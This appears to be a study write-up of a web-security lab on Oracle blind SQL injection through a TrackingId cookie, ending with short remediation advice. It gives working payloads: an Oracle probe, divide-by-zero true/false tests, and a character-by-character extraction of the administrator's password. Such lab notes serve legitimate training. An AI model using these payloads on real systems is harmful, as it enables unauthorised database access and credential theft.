# Lab: Blind SQL Injection with Conditional Errors

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [Blind SQL injection with conditional errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)

## Overview

The `TrackingId` cookie is vulnerable to blind SQL injection on an Oracle database. The application returns no visible difference for true/false conditions but does return a 500 error when a database error occurs. By triggering a divide-by-zero error on true conditions, each character of the administrator's password can be inferred.

## Key Concepts

- **Error-based blind injection:** Instead of a content difference, the signal is HTTP 200 (no error) vs HTTP 500 (database error).
- **Oracle CASE expression:** `CASE WHEN (condition) THEN TO_CHAR(1/0) ELSE 'a' END` causes a division by zero (error/500) when the condition is true.
- **Oracle syntax:** Oracle requires `FROM dual` for queries not targeting a real table.

## Attack Flow

### Step 1 — Confirm Oracle DB

```
' UNION SELECT NULL FROM dual--   ← 200: Oracle confirmed
```

### Step 2 — Confirm error-based signal

```
' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--  ← 500
' AND (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--  ← 200
```

### Step 3 — Extract password character by character

```
' AND (SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--
```

500 → character matches; 200 → try next character.

### Step 4 — Log in as administrator

Assemble password from all 20 characters — lab solved.

## Remediation

- Use parameterised queries.
- Suppress detailed database errors in production responses.
